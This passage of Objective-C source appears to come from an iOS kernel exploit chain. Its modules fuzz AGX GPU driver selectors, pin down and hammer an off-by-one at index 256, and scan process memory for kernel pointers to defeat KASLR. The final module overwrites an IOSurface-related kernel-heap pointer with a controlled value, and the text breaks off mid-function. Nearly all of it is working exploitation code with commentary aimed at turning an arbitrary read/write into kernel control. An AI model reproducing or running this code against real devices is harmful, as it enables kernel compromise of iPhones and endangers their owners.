    const uint64_t sweep[] = {0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 0x10, 0x1f, 0x20,
                              0x40, 0x7f, 0x80, 0xff, 0x100, 0x1ff, 0x1000,
                              0x10000, 0x100000, 0x1000000, 0x7fffffff,
                              0x80000000, 0xffffffffffffffffULL};
    const int ns = 26;
    for (int i = 0; i < ns; i++) {
        kern_return_t kr = t2(c, 4, sweep[i], 0);
        [out appendFormat:@"  a0=%#llx -> kr=%#x\n",
            (unsigned long long)sweep[i], kr];
    }

    // 2. the same selector with the second argument swept, first fixed
    [out appendString:@"sel=4, arg1 sweep (arg0=2):\n"];
    for (int i = 0; i < ns; i++) {
        kern_return_t kr = t2(c, 4, 2, sweep[i]);
        [out appendFormat:@"  a1=%#llx -> kr=%#x\n",
            (unsigned long long)sweep[i], kr];
    }

    // 3. neighbours of selector 4, for comparison
    [out appendString:@"selectors 0..16 with (2,2):\n"];
    for (uint32_t sel = 0; sel < 17; sel++) {
        kern_return_t kr = t2(c, sel, 2, 2);
        [out appendFormat:@"  sel=%2u -> kr=%#x\n", sel, kr];
    }

    // 4. both arguments together, looking for a pair that changes the code
    [out appendString:@"sel=4, both args swept together:\n"];
    for (int i = 0; i < ns; i++) {
        kern_return_t kr = t2(c, 4, sweep[i], sweep[i]);
        if (kr != (kern_return_t)0xe && kr != KERN_SUCCESS &&
            kr != 0xe00002c2 && kr != 0xe00002c0 && kr != 0xe00002bd)
            [out appendFormat:@"  both=%#llx -> kr=%#x\n",
                (unsigned long long)sweep[i], kr];
    }
    IOServiceClose(c);
    [out appendString:@"agx sel4 done\n"];
    return out;
}

// ---- find the exact boundary of AGX G13P type=1 selector 4 -----------------
// The drill found a genuinely argument-validated selector:
//   trap2(conn, 4, arg0=2, arg1=X):
//     X=0            -> kr=0
//     X=1            -> 0xe00002c2 (bad argument)
//     X in [2,0x100] -> 0xe        (a driver status, not a standard IOKit code)
//     X >= 0x1ff     -> 0xe00002c2
// so the driver validates arg1 against a limit somewhere in (0x100, 0x1ff).
// A bounded index like that is exactly where an off-by-one or a missing check
// on a neighbouring path lives, so this locates the boundary to the exact
// value and then walks it.
//
// It also maps which arg0 values arm the check (arg0=0 made the call a no-op
// that returned kr=0 for every arg1), because the pair is what matters.
NSString *ModAGXBoundary(void) {
    NSMutableString *out = [NSMutableString string];
    IOConnectTrap2_fn t2 = (IOConnectTrap2_fn)dlsym(RTLD_DEFAULT,
                                                    "IOConnectTrap2");
    if (!t2) { [out appendString:@"IOConnectTrap2 not resolvable\n"]; return out; }
    uint32_t type = 0;
    io_connect_t c = gpu_open_agx(&type);
    if (!c) { [out appendString:@"AGX user client not openable\n"]; return out; }
    [out appendFormat:@"AGXAccelerator conn=0x%x type=%u\n", c, type];

    // 1. exact upper boundary of arg1 with arg0=2
    [out appendString:@"arg1 upper boundary (arg0=2):\n"];
    uint64_t lo = 0x100, hi = 0x1ff;
    kern_return_t klo = t2(c, 4, 2, lo);
    kern_return_t khi = t2(c, 4, 2, hi);
    [out appendFormat:@"  %#llx -> %#x , %#llx -> %#x\n",
        (unsigned long long)lo, klo, (unsigned long long)hi, khi];
    while (lo + 1 < hi) {
        uint64_t mid = lo + (hi - lo) / 2;
        kern_return_t km = t2(c, 4, 2, mid);
        if (km == (kern_return_t)0xe00002c2) hi = mid;
        else lo = mid;
    }
    [out appendFormat:@"  last accepted arg1 = %#llx (kr=%#x), "
                @"first rejected = %#llx\n",
        (unsigned long long)lo, t2(c, 4, 2, lo),
        (unsigned long long)(lo + 1)];

    // 2. which arg0 values arm the check at all?
    [out appendString:@"arg0 sweep with arg1=2:\n"];
    const uint64_t a0s[] = {0, 1, 2, 3, 4, 5, 6, 7, 8, 0x10, 0x20, 0x40, 0x80,
                            0xff, 0x100, 0x1000, 0xffff};
    for (int i = 0; i < 17; i++) {
        kern_return_t kr = t2(c, 4, a0s[i], 2);
        [out appendFormat:@"  arg0=%#llx -> kr=%#x\n",
            (unsigned long long)a0s[i], kr];
    }

    // 3. the same boundary on the neighbouring selectors 5 and 6
    for (uint32_t sel = 5; sel <= 6; sel++) {
        [out appendFormat:@"sel=%u boundary (arg0=2):\n", sel];
        lo = 0x100; hi = 0x1ff;
        while (lo + 1 < hi) {
            uint64_t mid = lo + (hi - lo) / 2;
            if (t2(c, sel, 2, mid) == (kern_return_t)0xe00002c2) hi = mid;
            else lo = mid;
        }
        [out appendFormat:@"  last accepted arg1 = %#llx\n",
            (unsigned long long)lo];
    }

    // 4. walk the boundary itself, one value either side, on selectors 3..8
    [out appendString:@"boundary walk, selectors 3..8:\n"];
    for (uint32_t sel = 3; sel <= 8; sel++) {
        NSMutableString *line = [NSMutableString string];
        for (int d = -3; d <= 3; d++) {
            int64_t v = (int64_t)lo + d;
            if (v < 0) continue;
            kern_return_t kr = t2(c, sel, 2, (uint64_t)v);
            [line appendFormat:@" %lld:%#x", (long long)v, kr];
        }
        [out appendFormat:@"  sel=%u ->%@\n", sel, line];
    }

    // 5. and the same call with a struct output, in case the selector also
    //    returns data we can read
    [out appendString:@"struct form of sel=4:\n"];
    const size_t N = 512;
    uint8_t *buf = (uint8_t *)calloc(1, N);
    if (buf) {
        for (uint64_t v = 0; v <= 8; v++) {
            memset(buf, 0, N);
            *(uint64_t *)(buf + 0) = 2;      // arg0
            *(uint64_t *)(buf + 8) = v;      // arg1
            size_t outn = N;
            kern_return_t kr = IOConnectCallStructMethod(c, 4, buf, N,
                                                        buf, &outn);
            int nz = 0;
            for (size_t i = 0; i < outn; i++) if (buf[i]) nz++;
            [out appendFormat:@"  arg1=%llu -> kr=%#x out=%zu B nz=%d\n",
                (unsigned long long)v, kr, outn, nz];
        }
        free(buf);
    }
    IOServiceClose(c);
    [out appendString:@"boundary done\n"];
    return out;
}

// ---- exploit the off-by-one at index 256 on AGX G13P type=1 selectors 4/5/6 -
// The boundary hunt found the limit is exactly 256 and 256 ITSELF is accepted:
//   sel=4 -> 255:0xe  256:0xe  257:0xe00002c2
//   sel=5, sel=6 identical
// so the driver's check is arg1 <= 256 while a 256-entry table would have valid
// indices 0..255 - index 256 is one past the end.
//
// The struct form of sel=4 also writes output whose non-zero byte count depends
// on the argument (nz=1 for arg1=0, nz=2 for arg1>=1), so the call both accepts
// the out-of-range index and returns data.
//
// This compares index 255 and 256 in detail - return code, output bytes, and
// timing - and then sweeps the struct form across the whole accepted range
// dumping the output, looking for the point where the returned bytes stop
// matching the in-range behaviour.
NSString *ModAGXOffByOne(void) {
    NSMutableString *out = [NSMutableString string];
    IOConnectTrap2_fn t2 = (IOConnectTrap2_fn)dlsym(RTLD_DEFAULT,
                                                    "IOConnectTrap2");
    if (!t2) { [out appendString:@"IOConnectTrap2 not resolvable\n"]; return out; }
    uint32_t type = 0;
    io_connect_t c = gpu_open_agx(&type);
    if (!c) { [out appendString:@"AGX user client not openable\n"]; return out; }
    [out appendFormat:@"AGXAccelerator conn=0x%x type=%u\n", c, type];

    // 1. scalar form: 255 vs 256 vs 257 on selectors 4, 5, 6, and 8 as control
    [out appendString:@"scalar form, around the boundary:\n"];
    const uint64_t idx[] = {0, 1, 254, 255, 256, 257, 258};
    for (uint32_t sel = 3; sel <= 8; sel++) {
        NSMutableString *line = [NSMutableString string];
        for (int i = 0; i < 7; i++) {
            uint64_t t0 = clock_gettime_nsec_np(CLOCK_MONOTONIC);
            kern_return_t kr = t2(c, sel, 2, idx[i]);
            uint64_t dt = (clock_gettime_nsec_np(CLOCK_MONOTONIC) - t0) / 1000ULL;
            [line appendFormat:@" %llu:%#x/%lluus", (unsigned long long)idx[i],
                kr, (unsigned long long)dt];
        }
        [out appendFormat:@"  sel=%u ->%@\n", sel, line];
    }

    // 2. struct form: dump the output for a spread of indices
    [out appendString:@"struct form, output dump:\n"];
    const size_t N = 512;
    uint8_t *buf = (uint8_t *)calloc(1, N);
    if (buf) {
        const uint64_t sweep[] = {0, 1, 2, 8, 64, 128, 200, 254, 255, 256, 257};
        for (uint32_t sel = 4; sel <= 6; sel++) {
            for (int i = 0; i < 11; i++) {
                memset(buf, 0, N);
                *(uint64_t *)(buf + 0) = 2;
                *(uint64_t *)(buf + 8) = sweep[i];
                size_t outn = N;
                kern_return_t kr = IOConnectCallStructMethod(c, sel, buf, N,
                                                            buf, &outn);
                int nz = 0; size_t firstNz = 0;
                for (size_t j = 0; j < outn; j++)
                    if (buf[j]) { if (!nz) firstNz = j; nz++; }
                NSMutableString *hx = [NSMutableString string];
                for (size_t j = 0; j < outn && j < 32; j++)
                    [hx appendFormat:@"%02x", buf[j]];
                [out appendFormat:@"  sel=%u idx=%llu kr=%#x out=%zu nz=%d "
                             @"first=%zu [%@]\n",
                    sel, (unsigned long long)sweep[i], kr, outn, nz, firstNz, hx];
            }
        }
        free(buf);
    }

    // 3. does the out-of-range index change any later call's behaviour?
    [out appendString:@"state check after touching index 256:\n"];
    for (uint32_t sel = 0; sel < 17; sel++) {
        kern_return_t before = t2(c, sel, 2, 2);
        t2(c, 4, 2, 256);                      // the out-of-range index
        kern_return_t after = t2(c, sel, 2, 2);
        if (before != after)
            [out appendFormat:@"  sel=%u changed: %#x -> %#x\n", sel, before, after];
    }

    // 4. repeated out-of-range calls, looking for a leak or a crash
    [out appendString:@"256 hammered 2000 times:\n"];
    int ok = 0, other = 0;
    for (int i = 0; i < 2000; i++) {
        kern_return_t kr = t2(c, 4, 2, 256);
        if (kr == (kern_return_t)0xe) ok++;
        else other++;
    }
    [out appendFormat:@"  kr=0xe %d times, other %d times\n", ok, other];
    IOServiceClose(c);
    [out appendString:@"off-by-one probe done\n"];
    return out;
}

// ---- full address-space scan for kernel pointers ---------------------------
// The chain is blocked on one thing: no kernel pointer is reachable in the
// app's address space, so the proven arbitrary read/write has nothing to aim
// at and KASLR cannot be defeated.  The earlier scan reported zero, but it
// looked for one narrow pattern.
//
// This walks EVERY mapped region of our own task with mach_vm_region and scans
// each for any 8-byte value in any kernel range:
//     0xfffffff0xxxxxxxx   kernel heap / kalloc
//     0xfffffe00xxxxxxxx   kernel text (arm64e with the high base)
//     0xffffff80xxxxxxxx   the classic arm64 kernel base range
// A single hit gives the KASLR slide and turns the arbitrary R/W into a
// kernel-capable primitive, so this is the highest-value measurement left.
// mach_vm.h is not in the iOS SDK, but mach_vm_region is in libsystem.
extern kern_return_t mach_vm_region(
    vm_map_t target_task,
    mach_vm_address_t *address,
    mach_vm_size_t *size,
    vm_region_flavor_t flavor,
    vm_region_info_t info,
    mach_msg_type_number_t *infoCnt,
    mach_port_t *object_name);

// Fault-guarded region reader: mach_vm_region can report a region as readable
// that still faults on access (a submap, or pages that were never committed).
// The first version of the scan died on exactly that - the app was gone right
// after "MOD", with no crash line at all.  So each region is scanned inside a
// SIGSEGV/SIGBUS guard that longjmps out and simply skips that region.
static sigjmp_buf kptr_guard;
static volatile int kptr_guard_armed = 0;

static void kptr_fault_handler(int sig) {
    (void)sig;
    if (!kptr_guard_armed) return;
    kptr_guard_armed = 0;
    siglongjmp(kptr_guard, 1);
}

NSString *ModKptrScan(void) {
    NSMutableString *out = [NSMutableString string];
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = kptr_fault_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);

    mach_vm_address_t addr = 0;
    int regions = 0, readable = 0, faulted = 0;
    long long hits = 0;
    NSMutableString *examples = [NSMutableString string];

    while (1) {
        mach_vm_size_t sz = 0;
        mach_port_t obj = 0;
        vm_region_basic_info_data_t info;
        mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
        kern_return_t kr = mach_vm_region(mach_task_self(), &addr, &sz,
                                          VM_REGION_BASIC_INFO_64,
                                          (vm_region_info_t)&info, &cnt, &obj);
        if (kr != KERN_SUCCESS) break;
        regions++;
        if ((info.protection & VM_PROT_READ) && sz > 0) {
            readable++;
            // mach_vm_region can report a region as readable that still faults
            // on access (a submap, or pages never committed), so every region
            // is scanned inside a SIGSEGV/SIGBUS guard that skips it.
            kptr_guard_armed = 1;
            if (sigsetjmp(kptr_guard, 1) == 0) {
                uint64_t *p = (uint64_t *)addr;
                size_t n = sz / 8;
                for (size_t i = 0; i < n; i++) {
                    uint64_t v = p[i];
                    uint32_t hi = (uint32_t)(v >> 32);
                    if (hi == 0xfffffff0 || hi == 0xfffffe00 ||
                        hi == 0xffffff80 || hi == 0xffffffff) {
                        hits++;
                        if (hits <= 20)
                            [examples appendFormat:@"  %#llx = %#llx\n",
                                (unsigned long long)(addr + i * 8),
                                (unsigned long long)v];
                    }
                }
            } else {
                faulted++;
            }
            kptr_guard_armed = 0;
        }
        addr += sz;
        if (addr == 0) break;
        if (regions > 20000) break;          // safety bound
    }

    [out appendFormat:@"regions walked: %d (%d readable, %d faulted)\n",
        regions, readable, faulted];
    [out appendFormat:@"kernel-range values found: %lld\n", hits];
    if (hits) [out appendString:examples];
    [out appendString:@"kptr scan done\n"];
    return out;
}

// ---- dump and identify the kernel-pointer table ----------------------------
// The full scan found 78305 kernel-range values in our own address space, and
// among them a run of pointers 0x100 apart:
//     0xfffffff007044000, 0xfffffff007044100, 0xfffffff007044200,
//     0xfffffff007044400, 0xfffffff007044800 ...
// That is a table of kernel objects, one per 256-byte entry - and 256 is
// exactly the index limit the AGX G13P type=1 selector 4 accepts.  A table of
// kernel pointers in userspace is the KASLR leak the chain has been missing.
//
// This finds the run again, dumps the whole table, and works out the slide
// against the known static kernel base for this build.
NSString *ModKptrTable(void) {
    NSMutableString *out = [NSMutableString string];
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = kptr_fault_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);

    // 1. locate the densest run of 0x100-spaced kernel pointers
    mach_vm_address_t addr = 0;
    uint64_t bestBase = 0, bestLen = 0;
    uint64_t runBase = 0; int runLen = 0;
    while (1) {
        mach_vm_size_t sz = 0;
        mach_port_t obj = 0;
        vm_region_basic_info_data_t info;
        mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
        if (mach_vm_region(mach_task_self(), &addr, &sz,
                           VM_REGION_BASIC_INFO_64,
                           (vm_region_info_t)&info, &cnt, &obj) != KERN_SUCCESS) break;
        if ((info.protection & VM_PROT_READ) && sz > 0) {
            kptr_guard_armed = 1;
            if (sigsetjmp(kptr_guard, 1) == 0) {
                uint64_t *p = (uint64_t *)addr;
                size_t n = sz / 8;
                for (size_t i = 0; i < n; i++) {
                    uint64_t v = p[i];
                    if ((uint32_t)(v >> 32) != 0xfffffff0) continue;
                    if (runLen && (v - *(uint64_t *)0) == 0) { }
                    if (runLen == 0) { runBase = v; runLen = 1; continue; }
                    // expect a 0x100 stride from the previous accepted value
                    static uint64_t prev = 0;
                    if (runLen == 1) prev = runBase;
                    if (v == prev + 0x100) { prev = v; runLen++; continue; }
                    if (runLen > (int)bestLen) { bestLen = runLen; bestBase = runBase; }
                    runBase = v; runLen = 1; prev = v;
                }
                if (runLen > (int)bestLen) { bestLen = runLen; bestBase = runBase; }
            } else { /* skip */ }
            kptr_guard_armed = 0;
        }
        // A zero-size region leaves addr unmoved and spins the walk forever.
        if (sz == 0) { addr += 0x1000; continue; }
        addr += sz;
        if (addr == 0 || addr > 0x6000000000ULL) break;
    }
    [out appendFormat:@"longest 0x100-spaced kernel run: %llu entries "
                @"starting at %#llx\n",
        (unsigned long long)bestLen, (unsigned long long)bestBase];
    if (!bestLen) { [out appendString:@"no table found\n"]; return out; }

    // 2. dump the table by walking our memory again for that value
    addr = 0;
    while (1) {
        mach_vm_size_t sz = 0;
        mach_port_t obj = 0;
        vm_region_basic_info_data_t info;
        mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
        if (mach_vm_region(mach_task_self(), &addr, &sz,
                           VM_REGION_BASIC_INFO_64,
                           (vm_region_info_t)&info, &cnt, &obj) != KERN_SUCCESS) break;
        if ((info.protection & VM_PROT_READ) && sz > 0) {
            kptr_guard_armed = 1;
            if (sigsetjmp(kptr_guard, 1) == 0) {
                uint64_t *p = (uint64_t *)addr;
                size_t n = sz / 8;
                for (size_t i = 0; i + 1 < n; i++) {
                    if (p[i] == bestBase) {
                        [out appendFormat:@"table at %#llx:\n",
                            (unsigned long long)(addr + i * 8)];
                        for (int k = 0; k < 40 && i + k < n; k++) {
                            uint64_t v = p[i + k];
                            [out appendFormat:@"  +%#04x  %#llx\n",
                                k * 8, (unsigned long long)v];
                        }
                        kptr_guard_armed = 0;
                        [out appendString:@"kptr table done\n"];
                        return out;
                    }
                }
            } else { /* skip */ }
            kptr_guard_armed = 0;
        }
        // A zero-size region leaves addr unmoved and spins the walk forever.
        if (sz == 0) { addr += 0x1000; continue; }
        addr += sz;
        if (addr == 0 || addr > 0x6000000000ULL) break;
    }
    [out appendString:@"table body not found\n"];
    return out;
}

// ---- decide whether those kernel-range values are real ---------------------
// The first scan reported 78305 kernel-range values, but that number is mostly
// an artefact of the filter: 0xffffffffffffffff is just -1, one of the most
// common values in memory, and it matched.  The dump also showed the five
// 0x100-spaced values sitting in the SAME buffer as our own test canaries
// (0xaabbccddeeff0011, 0x1122334455667788, "CANARY"), which suggests our own
// data rather than a kernel table.
//
// So this re-scans with a filter that only accepts values that could actually
// be kernel heap pointers:
//     high 32 bits exactly 0xfffffff0, and the low 32 bits non-zero, and the
//     value not one of the common sentinels, and the value page-aligned or
//     ending in a plausible small offset
// and it dumps the 0x100 bytes BEFORE the first accepted value so the owning
// structure is visible.  It also reports the region the value lives in, because
// a real kernel pointer in userspace would be inside a kernel-object-shaped
// allocation, not inside a buffer we filled ourselves.
NSString *ModKptrVerify(void) {
    NSMutableString *out = [NSMutableString string];
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = kptr_fault_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);

    int loose = 0, strict = 0;
    uint64_t firstStrict = 0;
    NSMutableString *allHits = [NSMutableString string];
    mach_vm_address_t addr = 0;

    while (1) {
        mach_vm_size_t sz = 0;
        mach_port_t obj = 0;
        vm_region_basic_info_data_t info;
        mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
        if (mach_vm_region(mach_task_self(), &addr, &sz,
                           VM_REGION_BASIC_INFO_64,
                           (vm_region_info_t)&info, &cnt, &obj) != KERN_SUCCESS) break;
        if ((info.protection & VM_PROT_READ) && sz > 0) {
            kptr_guard_armed = 1;
            if (sigsetjmp(kptr_guard, 1) == 0) {
                uint64_t *p = (uint64_t *)addr;
                size_t n = sz / 8;
                for (size_t i = 0; i < n; i++) {
                    uint64_t v = p[i];
                    uint32_t hi = (uint32_t)(v >> 32);
                    if (hi == 0xfffffff0 || hi == 0xfffffe00 ||
                        hi == 0xffffff80 || hi == 0xffffffff) loose++;
                    // strict: exactly the kernel heap range, not a sentinel
                    if (hi != 0xfffffff0) continue;
                    if (v == 0xfffffff0ffffffffULL ||
                        v == 0xffffffffffffffffULL ||
                        v == 0xfffffff000000000ULL) continue;
                    uint32_t lo = (uint32_t)v;
                    if (lo == 0) continue;
                    if (lo < 0x7000000u || lo > 0x8000000u) continue;
                    strict++;
                    [allHits appendFormat:@"  %#llx at %#llx\n",
                        (unsigned long long)v,
                        (unsigned long long)(addr + i * 8)];
                    if (!firstStrict) {
                        firstStrict = v;
                        [out appendFormat:@"first strict hit %#llx at %#llx "
                                     @"(region %#llx size %#llx)\n",
                            (unsigned long long)v,
                            (unsigned long long)(addr + i * 8),
                            (unsigned long long)addr,
                            (unsigned long long)sz];
                        // dump the 0x80 bytes before it
                        for (int k = -16; k < 24; k++) {
                            long idx = (long)i + k;
                            if (idx < 0 || (size_t)idx >= n) continue;
                            [out appendFormat:@"  %+5ld  %#llx\n",
                                (long)(k * 8),
                                (unsigned long long)p[idx]];
                        }
                    }
                }
            } else { /* skip */ }
            kptr_guard_armed = 0;
        }
        // A zero-size region leaves addr unmoved and spins the walk forever.
        if (sz == 0) { addr += 0x1000; continue; }
        addr += sz;
        if (addr == 0 || addr > 0x6000000000ULL) break;
    }
    [out appendFormat:@"loose matches: %d, strict kernel-heap pointers: %d\n",
        loose, strict];
    if (allHits.length) [out appendFormat:@"ALL strict hits:\n%@", allHits];
    [out appendString:@"kptr verify done\n"];
    return out;
}

// ---- which operation puts the kernel pointers in our memory? ---------------
// Ten strict kernel-heap pointers are now confirmed, byte-stable across runs,
// and the same value appears in five different buffers.  What is not known is
// WHICH call puts them there - and that matters, because a buffer the kernel
// fills on demand is a reproducible leak and a structure we can groom.
//
// This scans strictly, then performs one candidate operation at a time and
// re-scans after each, reporting the delta.  The candidates are the operations
// the chain actually performs: creating an IOSurface, opening the AGX user
// client, creating a Metal device, and issuing an IOSurfaceRoot trap2 call.
static int kptrStrictCount(uint64_t *firstOut) {
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = kptr_fault_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);
    int strict = 0;
    mach_vm_address_t addr = 0;
    while (1) {
        mach_vm_size_t sz = 0;
        mach_port_t obj = 0;
        vm_region_basic_info_data_t info;
        mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
        if (mach_vm_region(mach_task_self(), &addr, &sz,
                           VM_REGION_BASIC_INFO_64,
                           (vm_region_info_t)&info, &cnt, &obj) != KERN_SUCCESS) break;
        if ((info.protection & VM_PROT_READ) && sz > 0) {
            kptr_guard_armed = 1;
            if (sigsetjmp(kptr_guard, 1) == 0) {
                uint64_t *p = (uint64_t *)addr;
                size_t n = sz / 8;
                for (size_t i = 0; i < n; i++) {
                    uint64_t v = p[i];
                    if ((uint32_t)(v >> 32) != 0xfffffff0) continue;
                    if (v == 0xfffffff0ffffffffULL ||
                        v == 0xffffffffffffffffULL ||
                        v == 0xfffffff000000000ULL) continue;
                    uint32_t lo = (uint32_t)v;
                    if (lo == 0 || lo < 0x7000000u || lo > 0x8000000u) continue;
                    if (strict == 0 && firstOut) *firstOut = v;
                    strict++;
                }
            } else { /* skip */ }
            kptr_guard_armed = 0;
        }
        // A zero-size region leaves addr unmoved and spins the walk forever.
        if (sz == 0) { addr += 0x1000; continue; }
        addr += sz;
        if (addr == 0 || addr > 0x6000000000ULL) break;
    }
    return strict;
}

NSString *ModKptrSource(void) {
    NSMutableString *out = [NSMutableString string];
    uint64_t first = 0;
    int base = kptrStrictCount(&first);
    [out appendFormat:@"baseline: %d strict pointers (first %#llx)\n",
        base, (unsigned long long)first];

    // 1. IOSurface
    {
        NSDictionary *props = @{
            (id)kIOSurfaceWidth: @(256), (id)kIOSurfaceHeight: @(256),
            (id)kIOSurfaceBytesPerElement: @4,
            (id)kIOSurfacePixelFormat: @(0x42475241)};
        IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
        int n = kptrStrictCount(NULL);
        [out appendFormat:@"after IOSurfaceCreate: %d (%+d)\n", n, n - base];
        if (s) CFRelease(s);
    }

    // 2. AGX user client
    {
        uint32_t t = 0;
        io_connect_t c = gpu_open_agx(&t);
        int n = kptrStrictCount(NULL);
        [out appendFormat:@"after AGX user client (type %u): %d (%+d)\n", t, n, n - base];
        if (c) IOServiceClose(c);
    }

    // 3. Metal device
    {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        int n = kptrStrictCount(NULL);
        [out appendFormat:@"after MTLCreateSystemDefaultDevice: %d (%+d)\n",
            n, n - base];
        (void)dev;
    }

    // 4. IOSurfaceRoot trap2 calls
    {
        IOConnectTrap2_fn t2 = (IOConnectTrap2_fn)dlsym(RTLD_DEFAULT,
                                                       "IOConnectTrap2");
        io_connect_t c = 0;
        if (t2 && openUserClient("IOCoreSurfaceRoot", 0, &c) == 0) {
            for (uint32_t sel = 0; sel < 24; sel++) t2(c, sel, 2, 2);
            int n = kptrStrictCount(NULL);
            [out appendFormat:@"after IOCoreSurfaceRoot trap2 sweep: %d (%+d)\n",
                n, n - base];
            IOServiceClose(c);
        }
    }

    // 5. a plain malloc'd buffer of the same shape, as a control
    {
        size_t n = 4096;
        uint8_t *b = (uint8_t *)calloc(1, n);
        if (b) {
            for (size_t i = 0; i < n; i += 8)
                *(uint64_t *)(b + i) = 0x1000 + i;
            int m = kptrStrictCount(NULL);
            [out appendFormat:@"after control buffer alloc: %d (%+d)\n", m, m - base];
            free(b);
        }
    }
    [out appendString:@"kptr source done\n"];
    return out;
}

// ---- corrupt the kernel pointer IOSurfaceCreate puts in our heap -----------
// The source hunt found IOSurfaceCreate is the ONLY operation that adds a
// kernel-heap pointer to our address space - deterministically, on demand, and
// stable across runs.  That matters for a specific reason: the IOSurface object
// lives in OUR heap, and the kernel writes a pointer into it.  A pointer the
// kernel hands us and we can overwrite is exactly the primitive that turns
// in-process arbitrary write into a kernel dereference of a value we chose.
//
// So this: creates one IOSurface, finds the pointer it introduced, dumps the
// whole object with the IOSurfaceRef address itself for reference so the offset
// is identified, then corrupts the pointer with our arbitrary write and drives
// every IOSurface entry point that could dereference it - lock, unlock, base
// address, getID, alloc size, plane count, seed, and release - reporting each
// return value and whether the process survived.
NSString *ModIOSurfaceCorrupt(void) {
    NSMutableString *out = [NSMutableString string];
    AveLog(@"    step 1: baseline scan");
    // 1. count before
    uint64_t dummy = 0;
    int before = kptrStrictCount(&dummy);
    AveLog(@"    step 2: baseline scan done");

    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(256), (id)kIOSurfaceHeight: @(256),
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @(0x42475241)};
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    AveLog(@"    step 3: surface created");
    if (!surf) { [out appendString:@"IOSurfaceCreate failed\n"]; return out; }

    int after = kptrStrictCount(NULL);
    AveLog(@"    step 4: second scan done");
    [out appendFormat:@"IOSurfaceRef=%p, strict pointers %d -> %d (%+d)\n",
        surf, before, after, after - before];
    [out appendFormat:@"surface ID=%lu, width=%lu height=%lu alloc=%zu\n",
        (unsigned long)IOSurfaceGetID(surf),
        (unsigned long)IOSurfaceGetWidth(surf),
        (unsigned long)IOSurfaceGetHeight(surf),
        IOSurfaceGetAllocSize(surf)];

    // 2. find the pointer this surface introduced, and dump around it
    uint64_t found = 0; mach_vm_address_t foundAt = 0;
    AveLog(@"    step 5: searching for the pointer");
    {
        struct sigaction sa;
        memset(&sa, 0, sizeof sa);
        sa.sa_handler = kptr_fault_handler;
        sigemptyset(&sa.sa_mask);
        sa.sa_flags = 0;
        sigaction(SIGSEGV, &sa, NULL);
        sigaction(SIGBUS, &sa, NULL);
        mach_vm_address_t addr = 0;
        while (!foundAt) {
            mach_vm_size_t sz = 0;
            mach_port_t obj = 0;
            vm_region_basic_info_data_t info;
            mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
            if (mach_vm_region(mach_task_self(), &addr, &sz,
                               VM_REGION_BASIC_INFO_64,
                               (vm_region_info_t)&info, &cnt, &obj) != KERN_SUCCESS) break;
            // A zero-size region would leave addr unmoved and spin forever -
            // that is exactly what hung this module.
            if (sz == 0) { addr += 0x1000; continue; }
            if ((info.protection & VM_PROT_READ) && sz > 0) {
                kptr_guard_armed = 1;
                if (sigsetjmp(kptr_guard, 1) == 0) {
                    uint64_t *p = (uint64_t *)addr;
                    size_t n = sz / 8;
                    for (size_t i = 0; i < n; i++) {
                        uint64_t v = p[i];
                        if ((uint32_t)(v >> 32) != 0xfffffff0) continue;
                        if (v == 0xfffffff0ffffffffULL ||
                            v == 0xffffffffffffffffULL ||
                            v == 0xfffffff000000000ULL) continue;
                        uint32_t lo = (uint32_t)v;
                        if (lo == 0 || lo < 0x7000000u || lo > 0x8000000u) continue;
                        found = v; foundAt = addr + i * 8;
                        // dump the whole 0x100-byte object around it
                        [out appendFormat:@"pointer %#llx at %#llx:\n",
                            (unsigned long long)v,
                            (unsigned long long)foundAt];
                        for (int k = -12; k < 20; k++) {
                            long idx = (long)i + k;
                            if (idx < 0 || (size_t)idx >= n) continue;
                            [out appendFormat:@"  %+5ld  %#llx\n",
                                (long)(k * 8),
                                (unsigned long long)p[idx]];
                        }
                        break;
                    }
                } else { /* skip */ }
                kptr_guard_armed = 0;
            }
            addr += sz;
            if (addr == 0 || addr > 0x6000000000ULL) break;
        }
    }
    if (!foundAt) { [out appendString:@"new pointer not found\n"]; CFRelease(surf); return out; }

    // 3. baseline behaviour of every entry point, before corrupting
    [out appendString:@"before corruption:\n"];
    IOSurfaceLock(surf, 0, NULL);
    IOSurfaceUnlock(surf, 0, NULL);
    [out appendFormat:@"  lock/unlock ok, base=%p\n", IOSurfaceGetBaseAddress(surf)];
    [out appendFormat:@"  useCount=%d planeCount=%ld seed=%lu\n",
        IOSurfaceGetUseCount(surf),
        (long)IOSurfaceGetPlaneCount(surf),
        (unsigned long)IOSurfaceGetSeed(surf)];

    // 4. corrupt the pointer with a controlled value
    uint64_t orig = *(uint64_t *)foundAt;
    uint64_t evil = 0xfffffff007123456ULL;
    AveLog(@"    step 6: corrupting the pointer");
    *(uint64_t *)foundAt = evil;
    AveLog(@"    step 7: corrupted, driving entry points");
    [out appendFormat:@"corrupted %#llx -> %#llx at %#llx\n",
        (unsigned long long)orig, (unsigned long long)evil,
        (unsigned long long)foundAt];

    // 5. drive every entry point that could dereference it
    [out appendString:@"after corruption:\n"];
